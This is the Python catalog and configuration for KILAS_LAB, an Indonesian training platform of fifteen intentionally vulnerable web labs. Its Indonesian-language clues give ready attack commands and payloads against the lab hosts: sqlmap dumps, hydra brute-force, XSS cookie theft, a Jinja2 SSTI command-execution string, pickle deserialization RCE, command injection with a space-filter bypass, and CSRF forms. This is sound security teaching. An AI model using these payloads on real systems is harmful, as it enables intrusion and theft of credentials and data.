# KILAS_LAB (Kelas Interaktif Lab Analisis Siber)
# Core Configuration & Lab Catalog

import os
import hashlib
import socket

# Ensure local requests bypass any sandbox/system proxies
os.environ["no_proxy"] = "127.0.0.1,localhost,0.0.0.0,::1,*"
os.environ["NO_PROXY"] = "127.0.0.1,localhost,0.0.0.0,::1,*"

BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
DATA_DIR = os.path.join(BASE_DIR, "data")
WORDLISTS_DIR = os.path.join(BASE_DIR, "wordlists")
os.makedirs(DATA_DIR, exist_ok=True)

# Dashboard listens on every interface so VMs / other OSes on the LAN can reach it.
PLATFORM_HOST = "0.0.0.0"
PLATFORM_PORT = 5000

def detect_lan_ip() -> str:
    """Router-assigned IPv4 of the default-route interface: the address other machines scan.
    connect() on a UDP socket emits no packet; it only makes the OS pick its outbound interface."""
    candidates = []
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
            sock.connect(("8.8.8.8", 80))
            candidates.append(sock.getsockname()[0])
    except OSError:
        pass
    try:
        # Offline fallback (lab VM without internet): interfaces bound to the hostname,
        # resolved locally without touching any route.
        for ip in socket.gethostbyname_ex(socket.gethostname())[2]:
            if ip != "127.0.0.1" and ip not in candidates:
                candidates.append(ip)
    except OSError:
        pass
    return candidates[0] if candidates else "127.0.0.1"

# Address advertised to attackers. Set KILAS_IP if auto-detection picks the wrong
# interface (active VPN, VirtualBox host-only adapter such as 192.168.56.1, etc.).
LAB_HOST = os.environ.get("KILAS_IP") or detect_lan_ip()

def target_url(port: int) -> str:
    """HTTP URL of a service on this host as seen from the LAN."""
    host = f"[{LAB_HOST}]" if ":" in LAB_HOST else LAB_HOST
    return f"http://{host}:{port}"

# Secret salt used for one-way cryptographic flag hashing
FLAG_SALT = "KILAS_CYBER_ACADEMY_SALT_v1_2026"

def hash_flag(flag_text: str) -> str:
    """Produces SHA-256 salted hash of the flag for zero-leak storage."""
    return hashlib.sha256((FLAG_SALT + flag_text.strip()).encode()).hexdigest()

LABS = [
    # -------------------------------------------------------------
    # CATEGORY 1: KALI LINUX TOOLS LABS (5 LABS)
    # -------------------------------------------------------------
    {
        "id": "lab_01_sqlmap",
        "name": "Nexus Tech Commerce",
        "category": "Kali Linux Tools",
        "tool": "sqlmap",
        "difficulty": "Beginner - Intermediate",
        "port": 8001,
        "points": 100,
        "target_type": "E-Commerce Catalog",
        "synopsis": "Modern e-commerce platform with product filter & sort mechanisms vulnerable to SQL Injection.",
        "attack_surface": "GET /api/products?category=gaming&sort=price",
        "sub_topics": [
            "SQL Injection Detection & Parameter Fuzzing",
            "Bypassing Simple WAF/Filter Rules via Tamper Scripts",
            "Database Schema Enumeration with sqlmap (--dbs, --tables, --dump)",
            "Securing Database Queries using Prepared Statements (PDO / Parameterized)"
        ],
        "scenario": (
            "Nexus Tech adalah toko retail perangkat keras komputer daring. Sebagai seorang bug hunter, Anda "
            "diminta melakukan audit penetration testing. Di halaman katalog produk, fitur filter dan sorting "
            "mengirimkan parameter langsung ke query database SQLite internal tanpa validasi yang ketat. "
            "Eksploitasi celah ini menggunakan sqlmap untuk mengekstraksi tabel rahasia 'flag_vault' di database."
        ),
        "clues": [
            "Perhatikan parameter 'sort' atau 'category' pada endpoint URL /api/products.",
            f"Coba jalankan: sqlmap -u \"http://{LAB_HOST}:8001/api/products?sort=price\" --batch --dbs",
            f"Gunakan opsi dump tabel spesifik: sqlmap -u \"http://{LAB_HOST}:8001/api/products?sort=price\" -T flag_vault --dump"
        ],
        "flag_hash": hash_flag("KILAS{sq1m4p_3xtr4ct_v4u1t_d8f20b9a1c}")
    },
    {
        "id": "lab_02_ffuf",
        "name": "FinTech Horizon Gateway",
        "category": "Kali Linux Tools",
        "tool": "ffuf / gobuster",
        "difficulty": "Intermediate",
        "port": 8002,
        "points": 150,
        "target_type": "FinTech Banking Portal",
        "synopsis": "Modern financial API gateway with hidden endpoints, custom headers, and sensitive backups.",
        "attack_surface": "Directory, File & Virtual Host Fuzzing (/api/v2/*, *.bak, *.json)",
        "sub_topics": [
            "Fuzzing Paths & Hidden Endpoints using FFUF / Gobuster",
            "Filtering Response Codes (-fc 404, 403, 301) and Match Sizes (-fs, -ms)",
            "Discovering Internal Developer Gateways & Leaked Backups",
            "Header-based Authentication Routing (X-Internal-Token)"
        ],
        "scenario": (
            "FinTech Horizon adalah portal perbankan digital. Sistem memiliki beberapa rute endpoint "
            "internal tersembunyi yang tidak tertaut di antarmuka navigasi. Pentester bertugas menemukan "
            "endpoint API tersembunyi serta file backup pengembang yang tertinggal di server menggunakan "
            "ffuf atau gobuster, kemudian mengakses vault transaksi internal."
        ),
        "clues": [
            f"Gunakan ffuf untuk fuzzing direktori web: ffuf -u http://{LAB_HOST}:8002/FUZZ -w wordlists/endpoints.txt -mc 200,301,403",
            f"Cari file konfigurasi atau backup dengan ekstensi: ffuf -u http://{LAB_HOST}:8002/FUZZ -w wordlists/endpoints.txt -e .bak,.json,.old -mc 200",
            "Ada endpoint rahasia di /api/v2/internal/vault yang membutuhkan header khusus 'X-Internal-Secret: fintech-dev-access-2026' yang bocor di file backup."
        ],
        "flag_hash": hash_flag("KILAS{ffuf_d1r3ct0ry_fuzz_g4t3w4y_7c3a91e5}")
    },
    {
        "id": "lab_03_hydra",
        "name": "Corporate Pulse HR Portal",
        "category": "Kali Linux Tools",
        "tool": "hydra",
        "difficulty": "Beginner - Intermediate",
        "port": 8003,
        "points": 100,
        "target_type": "Enterprise HR Directory",
        "synopsis": "Enterprise Staff & HR Portal vulnerable to user enumeration and credential brute-forcing.",
        "attack_surface": "POST /login (Username & Password Form)",
        "sub_topics": [
            "User Enumeration via Differential Response Analysis",
            "Configuring Hydra HTTP-POST Form Module",
            "Crafting Custom Wordlists & Credential Spraying",
            "Implementing Rate Limiting & Account Lockout Defense"
        ],
        "scenario": (
            "Corporate Pulse digunakan ribuan staf untuk absensi dan penggajian. Sistem login memiliki celah "
            "respons diferensial: jika username tidak ditemukan, sistem menampilkan pesan spesifik "
            "'Karyawan tidak terdaftar', sedangkan jika username benar tapi password salah, sistem "
            "menampilkan 'Kata sandi keliru'. Temukan akun staf yang sah, lalu gunakan Hydra untuk brute-force. "
            f"Wordlist bawaan lab bisa langsung diambil dari target tanpa membuka clue: "
            f"curl -O http://{LAB_HOST}:8003/wordlists/passwords.txt (juga tersedia rockyou di "
            "/usr/share/wordlists/rockyou.txt)."
        ),
        "clues": [
            "Coba beberapa username dari wordlists/usernames.txt secara manual untuk mengamati perbedaan respons sistem.",
            "Username yang valid di sistem ini adalah 'hr.director' atau 'budi.santoso'.",
            f"Jalankan hydra dengan wordlist rockyou: hydra -l hr.director -P /usr/share/wordlists/rockyou.txt {LAB_HOST} -s 8003 http-post-form \"/login:username=^USER^&password=^PASS^:Login gagal\"",
            f"Belum punya rockyou? Pakai wordlist bawaan lab: curl -O http://{LAB_HOST}:8003/wordlists/passwords.txt lalu hydra -l hr.director -P passwords.txt {LAB_HOST} -s 8003 http-post-form \"/login:username=^USER^&password=^PASS^:Login gagal\"",
        ],
        "flag_hash": hash_flag("KILAS{hydr4_cr3d_spr4y_hr_p0rt41_3e4982a7}")
    },
    {
        "id": "lab_04_nikto",
        "name": "Medix Health Record System",
        "category": "Kali Linux Tools",
        "tool": "nikto / nuclei",
        "difficulty": "Intermediate",
        "port": 8004,
        "points": 120,
        "target_type": "Hospital Clinical Management",
        "synopsis": "Clinical record portal with dangerous server misconfigurations, debug endpoints, and path traversal.",
        "attack_surface": "Server Misconfigurations, /debug/env, /uploads/, Path Traversal",
        "sub_topics": [
            "Automated Web Vulnerability Scanning with Nikto",
            "Security Header Analysis (Missing CSP, HSTS, X-Frame-Options)",
            "Exposed Diagnostic & Debug Endpoints (/debug/server-status)",
            "Path Traversal (/view-report?file=) Vulnerabilities"
        ],
        "scenario": (
            "Medix Health adalah sistem rekam medis klinik rumah sakit. Server mengalami sejumlah miskonfigurasi "
            "keamanan serius: file debug sensitif terbuka ke publik, direktori uploads dapat di-listing, dan "
            "endpoint unduh laporan medis rentan terhadap Path Traversal. Gunakan Nikto untuk memindai server "
            "dan eksploitasi celah yang ditemukan untuk membaca catatan rahasia audit medis."
        ),
        "clues": [
            f"Jalankan nikto: nikto -h http://{LAB_HOST}:8004",
            "Periksa temuan Nikto mengenai file debug di /debug/env atau parameter unduh di /api/download?file=...",
            "Coba manipulasi path traversal: /api/download?file=../../private/confidential_audit.txt"
        ],
        "flag_hash": hash_flag("KILAS{n1kt0_m1sc0nf1g_p4th_tr4v3rs41_99c4d1}")
    },
    {
        "id": "lab_05_nmap",
        "name": "AeroLogix Cargo Tracker",
        "category": "Kali Linux Tools",
        "tool": "nmap",
        "difficulty": "Intermediate",
        "port": 8005,
        "points": 120,
        "target_type": "Logistics & Supply Chain",
        "synopsis": "Logistics operations tracking portal with hidden diagnostic services, API docs, and header bypass.",
        "attack_surface": "Service Enumeration, Hidden Swagger API Docs, Header Spoofing",
        "sub_topics": [
            "Web Service Banner Grabbing & Fingerprinting with Nmap (-sV -sC)",
            "Scanning Alternative Web Services & API Paths",
            "Analyzing HTTP Options, Headers, and Hidden API Docs",
            "Internal Access Header Spoofing (X-Origin-Host / X-Forwarded-For)"
        ],
        "scenario": (
            "AeroLogix mengelola pelacakan kargo internasional. Aplikasi web menyembunyikan dokumentasi "
            "API manajemen logistik internal di path yang tidak dipublikasikan. Gunakan Nmap script "
            "(http-enum, http-headers, http-methods) untuk menganalisis server, temukan rute tersembunyi "
            "dan gunakan header otorisasi internal untuk membaca manifest kargo rahasia militer."
        ),
        "clues": [
            f"Jalankan nmap: nmap -p 8005 -sV --script http-enum,http-headers {LAB_HOST}",
            "Periksa rute tersembunyi /api-docs atau /ops/system-diagnostics.",
            "Untuk mengakses manifest rahasia, kirim header 'X-Cargo-Privilege: operational-superadmin' ke endpoint /ops/cargo-manifest"
        ],
        "flag_hash": hash_flag("KILAS{nm4p_s3rv1c3_3num_m4n1f3st_6b82f0}")
    },

    # -------------------------------------------------------------
    # CATEGORY 2: MANUAL WEB PENTEST & BUG BOUNTY LABS (5 LABS)
    # -------------------------------------------------------------
    {
        "id": "lab_06_idor",
        "name": "SecureCloud Vault & Invoicing",
        "category": "Manual Web Pentest",
        "tool": "Burp Suite / Manual Request Tampering",
        "difficulty": "Beginner - Intermediate",
        "port": 8006,
        "points": 150,
        "target_type": "SaaS Cloud Storage & Billing",
        "synopsis": "B2B Cloud Drive and Invoice repository with Broken Object Level Authorization (IDOR).",
        "attack_surface": "GET /api/documents/<doc_id>, GET /invoice/download?id=INV-1002",
        "sub_topics": [
            "Identifying Insecure Direct Object References (IDOR)",
            "Predictable Sequential vs Obfuscated Identifiers",
            "Horizontal vs Vertical Privilege Escalation",
            "Implementing Context-Aware Object Ownership Checks"
        ],
        "scenario": (
            "SecureCloud adalah platform SaaS untuk penyimpanan dokumen dan faktur keuangan perusahaan. "
            "Saat Anda login sebagai 'user_guest', Anda hanya dapat melihat dokumen milik akun Anda sendiri. "
            "Namun, endpoint pengunduhan faktur menggunakan parameter ID numerik yang dapat ditebak tanpa "
            "memeriksa kepemilikan sesi. Temukan faktur rahasia milik Chief Financial Officer (CFO) yang "
            "berisi rincian kompensasi eksekutif."
        ),
        "clues": [
            "Login dengan akun demo: demo_user / password123. Perhatikan request saat Anda membuka invoice Anda di Network tab.",
            "URL dokumen Anda berbentuk: /api/invoice?id=1045. Apa yang terjadi jika ID diubah menjadi 1001 atau 1000?",
            "Periksa ID faktur 1001 yang merupakan nomor faktur akuisisi rahasia dewan direksi."
        ],
        "flag_hash": hash_flag("KILAS{1d0r_fl4w_1nv01c3_3xp0sur3_22c8a9}")
    },
    {
        "id": "lab_07_logic",
        "name": "LuxeVault High-End Boutique",
        "category": "Manual Web Pentest",
        "tool": "Burp Suite / Browser DevTools / Python",
        "difficulty": "Intermediate",
        "port": 8007,
        "points": 200,
        "target_type": "Luxury E-Commerce Boutique",
        "synopsis": "Luxury jewelry shop vulnerable to negative quantity manipulation & price tampering.",
        "attack_surface": "POST /api/cart/add, POST /api/checkout",
        "sub_topics": [
            "Business Logic Vulnerabilities in E-Commerce Workflows",
            "Negative Quantity & Price Tampering Attacks",
            "Coupon Stacking & Race Condition Fundamentals",
            "Server-Side Price Validation and Idempotency"
        ],
        "scenario": (
            "LuxeVault menjual jam tangan mewah senilai ratusan juta rupiah. Akun Anda diberikan saldo awal "
            "sebesar Rp 500.000. Sebuah jam tangan 'Royal Tourbillon Diamond Edition' dijual seharga Rp 150.000.000. "
            "Sistem keranjang belanja menerima parameter 'quantity' dari klien tanpa validasi bilangan bulat positif "
            "pada sisi server, memungkinkan manipulasi total tagihan (teknik 'negative item balancing') atau manipulasi "
            "diskon kupon ganda. Beli jam tangan mewah tersebut hingga transaksi berhasil dan dapatkan sertifikat VIP!"
        ),
        "clues": [
            "Tambahkan item ke keranjang dan buka Network tab di browser DevTools atau Burp Suite HTTP history.",
            "Coba manipulasi request keranjang: Tambahkan 1 item mahal (Rp 150.000.000) dan item murah dengan kuantitas negatif, atau intercept checkout request.",
            "Sistem menerima kuantitas negatif untuk item aksesoris murah (misal: aksesoris strap kuantitas -150) sehingga total checkout menjadi Rp 0 atau di bawah saldo Anda!"
        ],
        "flag_hash": hash_flag("KILAS{b1z_10g1c_pr1c3_t4mp3r_lux3_88f12d}")
    },
    {
        "id": "lab_08_ssrf",
        "name": "WebHook & Cloud PDF Forge",
        "category": "Manual Web Pentest",
        "tool": "Manual Pentesting / Web Browser / Netcat",
        "difficulty": "Intermediate - Hard",
        "port": 8008,
        "points": 200,
        "target_type": "Cloud Automation & PDF SaaS",
        "synopsis": "WebHook previewer & URL-to-PDF renderer vulnerable to Server-Side Request Forgery.",
        "attack_surface": "POST /api/fetch-preview, POST /api/generate-pdf?url=",
        "sub_topics": [
            "Understanding Server-Side Request Forgery (SSRF) Mechanics",
            "Bypassing Localhost/Private IP Blacklists (127.0.0.1, 0.0.0.0, DNS)",
            "Accessing Cloud Instance Metadata (169.254.169.254 simulation)",
            "Querying Internal Microservices & Admin Endpoints"
        ],
        "scenario": (
            "PDF Forge adalah layanan konversi web ke PDF dan webhook previewer. Pengguna dapat memasukkan URL "
            "halaman web untuk digenerate menjadi preview. Server memproses URL tersebut langsung dari backend. "
            "Meskipun terdapat filter sederhana yang memblokir kata 'localhost', filter tersebut memiliki kelemahan "
            "bypass. Arahkan server untuk memanggil endpoint internal rahasia di 'http://127.0.0.1:8008/internal/metadata/keys' "
            "untuk mendapatkan kredensial root instance cloud."
        ),
        "clues": [
            "Fitur preview mengirimkan parameter 'url' ke server: POST /api/fetch-preview.",
            "Jika Anda memasukkan 'http://localhost/something', server memblokirnya dengan pesan 'Blocked Host'.",
            "Coba gunakan representasi alternatif localhost seperti: 'http://127.0.0.1:8008/internal/metadata/keys', 'http://0.0.0.0:8008/internal/metadata/keys', atau 'http://[::1]:8008/internal/metadata/keys'."
        ],
        "flag_hash": hash_flag("KILAS{ssrf_1nt3rn4l_m3t4d4t4_byp4ss_55a1e7}")
    },
    {
        "id": "lab_09_jwt",
        "name": "OmniAuth Single Sign-On",
        "category": "Manual Web Pentest",
        "tool": "CyberChef / jwt.io / Burp Suite",
        "difficulty": "Intermediate",
        "port": 8009,
        "points": 180,
        "target_type": "Enterprise SSO & Identity Provider",
        "synopsis": "SSO identity platform with JWT algorithm confusion ('none' alg & weak key forgery).",
        "attack_surface": "Bearer Token in Authorization Header / Cookie 'auth_token'",
        "sub_topics": [
            "Anatomy of JSON Web Tokens (Header.Payload.Signature)",
            "The Notorious 'alg': 'none' Vulnerability",
            "Brute-forcing Weak HMAC-SHA256 Signing Secrets",
            "Privilege Escalation via Role Claim Tampering"
        ],
        "scenario": (
            "OmniAuth adalah penyedia identitas terpusat (SSO) untuk portal eksekutif perusahaan. Setelah login, "
            "pengguna diberikan token JWT di cookie 'auth_token'. Backend memiliki kelemahan kritis: algoritma "
            "verifikasi menerima token yang memiliki header '\"alg\": \"none\"', serta kunci HMAC default yang "
            "sangat lemah ('secret123'). Rekayasa token JWT Anda agar memiliki payload '\"role\": \"executive_admin\"' "
            "untuk membuka Executive Strategic Dashboard yang dikunci."
        ),
        "clues": [
            "Login sebagai user biasa: 'guest_user' / 'guest123'. Buka Developer Tools -> Application -> Cookies dan periksa cookie 'auth_token'.",
            "Dekode JWT di jwt.io atau CyberChef. Amati bagian Header {'alg': 'HS256'} dan Payload {'username': 'guest_user', 'role': 'employee'}.",
            "Ubah 'role' menjadi 'executive_admin' dan ubah 'alg' menjadi 'none' (hilangkan signature di belakang titik kedua), atau gunakan signature dengan rahasia 'secret123'."
        ],
        "flag_hash": hash_flag("KILAS{jwt_4lg_n0n3_f0rg3ry_3sc4l4t3_19d4b6}")
    },
    {
        "id": "lab_10_xss",
        "name": "DevConnect Social Tech Forum",
        "category": "Manual Web Pentest",
        "tool": "Manual Browser / XSS Payloads",
        "difficulty": "Intermediate",
        "port": 8010,
        "points": 180,
        "target_type": "Developer Social Network & Forum",
        "synopsis": "Developer discussion board with filter bypass Stored XSS and automated Admin bot simulation.",
        "attack_surface": "POST /api/threads/create (Content & Comment Fields)",
        "sub_topics": [
            "Stored (Persistent) Cross-Site Scripting Fundamentals",
            "WAF & Regex Tag Filter Evasion (<script> stripped, <img>/svg vectors)",
            "Cookie Theft & Session Hijacking Mechanics",
            "Simulated Headless Admin Crawler Interactions"
        ],
        "scenario": (
            "DevConnect adalah forum komunitas programmer. Pengguna dapat membuat postingan dan memberikan komentar. "
            "Filter keamanan web melakukan sanitasi sederhana dengan menghapus tag '<script>', namun tidak memfilter "
            "event handler HTML5 seperti '<img src=x onerror=...>' atau SVG vectors. Selain itu, ada bot 'Admin Reviewer' "
            "yang secara otomatis memvalidasi postingan baru setiap 5 detik dengan session cookie 'admin_session_token'. "
            "Jalankan eksploitasi Stored XSS untuk mencuri cookie admin atau memicu bot admin mengekspos token rahasia ke thread."
        ),
        "clues": [
            "Buat postingan baru. Sistem memfilter kata '<script>', tetapi apakah sistem memfilter atribut HTML5?",
            "Coba payload: <img src=x onerror=\"document.getElementById('leak').innerText = document.cookie\"> atau kirim cookie admin ke endpoint /api/collector.",
            "Bot Admin secara otomatis membuka postingan baru dan memiliki cookie berisi flag rahasia KILAS{...}. Trik: buat payload yang menempelkan document.cookie ke komentar atau kirim via fetch('/api/log-leak?data=' + encodeURIComponent(document.cookie))."
        ],
        "flag_hash": hash_flag("KILAS{st0r3d_xss_4dm1n_b0t_c00k13_77e31b}")
    },
    {
        "id": "lab_11_ssti",
        "name": "MailCraft Campaign Automation",
        "category": "Manual Web Pentest",
        "tool": "Burp Suite / Jinja2 Payload Syntax",
        "difficulty": "Intermediate",
        "port": 8011,
        "points": 200,
        "target_type": "Email Marketing & SaaS Automation",
        "synopsis": "Dynamic email newsletter template customizer vulnerable to Server-Side Template Injection (SSTI).",
        "attack_surface": "POST /api/template/preview (Parameter: 'template_content')",
        "sub_topics": [
            "Server-Side Template Injection (SSTI) Identification",
            "Jinja2 Sandboxed vs Unsandboxed Evaluation",
            "Python MRO (Method Resolution Order) Traversal",
            "Remote Command & File Read Execution via Subclasses"
        ],
        "scenario": (
            "MailCraft menyediakan builder template email bagi tim marketing. Fitur preview template merender "
            "input string pengguna langsung menggunakan Jinja2 template engine tanpa konteks terisolasi. "
            "Uji ekspresi matematika seperti {{ 7*7 }} untuk memastikan keberadaan SSTI, lalu gunakan penjelajahan "
            "objek Python MRO untuk membaca file rahasia server 'flag.txt'."
        ),
        "clues": [
            "Kirim ekspresi {{ 7*7 }} pada input template email dan amati apakah hasilnya menjadi 49.",
            "Jinja2 di Python memungkinkan akses ke kelas dasar melalui: ''.__class__.__mro__[1].__subclasses__()",
            "Cari subclass yang memiliki akses ke modul subprocess atau file reader, atau gunakan: {{ lipsum.__globals__['os'].popen('cat flag.txt').read() }}"
        ],
        "flag_hash": hash_flag("KILAS{sst1_j1nj42_mro_c0d3_3x3c_41b8c0}")
    },
    {
        "id": "lab_12_deser",
        "name": "DataMesh Telemetry Gateway",
        "category": "Manual Web Pentest",
        "tool": "Python Scripting / Base64 Pickle Payload",
        "difficulty": "Intermediate - Hard",
        "port": 8012,
        "points": 220,
        "target_type": "IoT Data Observability & Telemetry",
        "synopsis": "IoT metrics pipeline vulnerable to Insecure Object Deserialization via Python pickle.",
        "attack_surface": "POST /api/telemetry/import-profile (Header: 'X-Session-Data' / Payload)",
        "sub_topics": [
            "Insecure Deserialization Vulnerability Mechanics",
            "Python __reduce__ Magic Method Exploitation",
            "Constructing Arbitrary Code Execution Payloads",
            "Safe Serialization Alternatives (JSON, Protocol Buffers)"
        ],
        "scenario": (
            "DataMesh memproses aliran metrik sensor IoT dari ribuan perangkat. Pengguna dapat mengimpor profil "
            "analitik yang di-encode dalam string Base64. Backend melakukan deserialisasi objek secara langsung "
            "menggunakan modul 'pickle' tanpa validasi integritas. Rekayasa payload serialisasi dengan metode "
            "__reduce__ untuk mengeksekusi instruksi dan membaca secret token sistem."
        ),
        "clues": [
            "Periksa payload ekspor profil pada Network tab yang menghasilkan string Base64.",
            "Buat class Python dengan method __reduce__ yang memanggil os.popen atau membaca file secret.",
            "Gunakan pickle.dumps(Exploit()) lalu base64 encode string tersebut dan kirimkan ke endpoint import profile."
        ],
        "flag_hash": hash_flag("KILAS{p1ckl3_d3s3r14l1z4t10n_r00t_88e41a}")
    },
    {
        "id": "lab_13_cmdi",
        "name": "NetGuard Network NOC Console",
        "category": "Manual Web Pentest",
        "tool": "Burp Suite / Command Injection Syntax",
        "difficulty": "Beginner - Intermediate",
        "port": 8013,
        "points": 160,
        "target_type": "Network Operations Center (NOC)",
        "synopsis": "Enterprise network diagnostic tool vulnerable to OS Command Injection with space filter bypass.",
        "attack_surface": "POST /api/diagnostics/ping (Parameter: 'host')",
        "sub_topics": [
            "OS Command Injection Principles (Concatenation Flaws)",
            "Command Chaining Operators (; , && , || , |)",
            "Bypassing Space Filters using Environment Variables ($IFS, ${PATH:0:1})",
            "Input Sanitization with Whitelisting and Execve Safeties"
        ],
        "scenario": (
            "NetGuard adalah konsol web NOC internal untuk menguji konektivitas server (ping / traceroute). "
            "Backend mengeksekusi perintah shell sistem secara langsung. Pengembang memasang filter sederhana "
            "yang memblokir karakter spasi ' '. Lakukan teknik bypass filter spasi shell Linux untuk mengekstrak "
            "file rahasia 'flag_vault.txt' dari sistem operasi target."
        ),
        "clues": [
            "Coba kirim target IP dengan pemisah perintah: 127.0.0.1;id atau 127.0.0.1&&whoami",
            "Sistem memblokir jika Anda mengetikkan karakter spasi ' '.",
            "Di Linux bash, spasi dapat digantikan dengan ${IFS}: misal 127.0.0.1;cat${IFS}flag_vault.txt"
        ],
        "flag_hash": hash_flag("KILAS{cmd_1nj3ct10n_byp4ss_f1lt3r_71d90e}")
    },
    {
        "id": "lab_14_race",
        "name": "ApexPay Wallet & Voucher Engine",
        "category": "Manual Web Pentest",
        "tool": "Turbo Intruder / Python Async Requests",
        "difficulty": "Intermediate",
        "port": 8014,
        "points": 200,
        "target_type": "Fintech E-Wallet & Payments",
        "synopsis": "Digital wallet promo engine vulnerable to Concurrency Limit Overrun (Race Condition).",
        "attack_surface": "POST /api/voucher/redeem (Parameter: 'voucher_code')",
        "sub_topics": [
            "Concurrency Flaws & Race Conditions (TOCTOU)",
            "Limit Overrun & Coupon Multi-Redemption",
            "Multi-threading Parallel HTTP Bursting",
            "Database Transactions, Row Locking & Atomic Counter Defense"
        ],
        "scenario": (
            "ApexPay memberikan voucher selamat datang 'NEWUSER100K' senilai Rp 100.000 yang seharusnya hanya "
            "bisa diklaim satu kali per akun. Saldo awal Anda Rp 0, sedangkan Kartu Anggota VIP Platinum berharga "
            "Rp 500.000. Karena kode validasi dan penambahan saldo di backend tidak dilindungi mutex/transaction lock, "
            "kirimkan burst request paralel dalam rentang milidetik untuk mengklaim voucher berulang kali hingga saldo mencukupi!"
        ),
        "clues": [
            "Coba klaim voucher NEWUSER100K sekali secara manual. Saldo Anda menjadi Rp 100.000 dan voucher ditandai terpakai.",
            "Gunakan tombol 'Reset Saldo' di lab untuk mengulang ke kondisi awal.",
            "Kirimkan 10 hingga 20 request POST /api/voucher/redeem secara paralel dalam waktu bersamaan menggunakan Python script atau Turbo Intruder!"
        ],
        "flag_hash": hash_flag("KILAS{r4c3_c0nd1t10n_t0ct0u_v0uch3r_93f882}")
    },
    {
        "id": "lab_15_csrf",
        "name": "CryptoVault Asset Custody",
        "category": "Manual Web Pentest",
        "tool": "HTML Exploit Page / Burp Suite PoC Generator",
        "difficulty": "Intermediate",
        "port": 8015,
        "points": 180,
        "target_type": "Crypto Exchange & Asset Custody",
        "synopsis": "Crypto exchange user settings missing anti-CSRF tokens with simulated victim bot.",
        "attack_surface": "POST /api/user/update-email (Missing Anti-CSRF Token / Lax SameSite)",
        "sub_topics": [
            "Cross-Site Request Forgery (CSRF) Vulnerability Lifecycle",
            "SameSite Cookie Policies (Lax vs Strict vs None)",
            "Crafting Auto-Submitting HTML Form Payloads",
            "Anti-CSRF Tokens, Re-Authentication & Custom Headers Defense"
        ],
        "scenario": (
            "CryptoVault mengelola dompet aset kripto. Endpoint pengubahan email pemulihan akun "
            "('POST /api/user/update-email') hanya mengandalkan session cookie tanpa token CSRF. "
            "Tersedia fitur 'Simulasikan Kunjungan Korban (VIP Trader Bot)'. Buat halaman HTML eksploitasi "
            "yang secara otomatis memicu pengubahan email trader menjadi milik Anda untuk merampas kunci brankas master!"
        ),
        "clues": [
            "Buka menu pengaturan profil. Amati request POST saat email diubah di Network tab: form hanya mengirim parameter 'email'.",
            "Tidak ada proteksi token acak (CSRF token) yang diverifikasi oleh server.",
            "Buat form HTML yang otomatis men-submit (misal onload=document.forms[0].submit()) ke /api/user/update-email dengan email 'attacker@kilas.id', lalu picu Bot Trader untuk membukanya!"
        ],
        "flag_hash": hash_flag("KILAS{csrf_st4t3_ch4ng3_m4st3r_k3y_64e29b}")
    }
]

# Stable keys for template/JS filtering, instead of matching display strings
CATEGORY_KEYS = {"Kali Linux Tools": "tools", "Manual Web Pentest": "manual"}
for lab in LABS:
    lab["category_key"] = CATEGORY_KEYS[lab["category"]]

# Quick map lookup by lab ID
LABS_BY_ID = {lab["id"]: lab for lab in LABS}
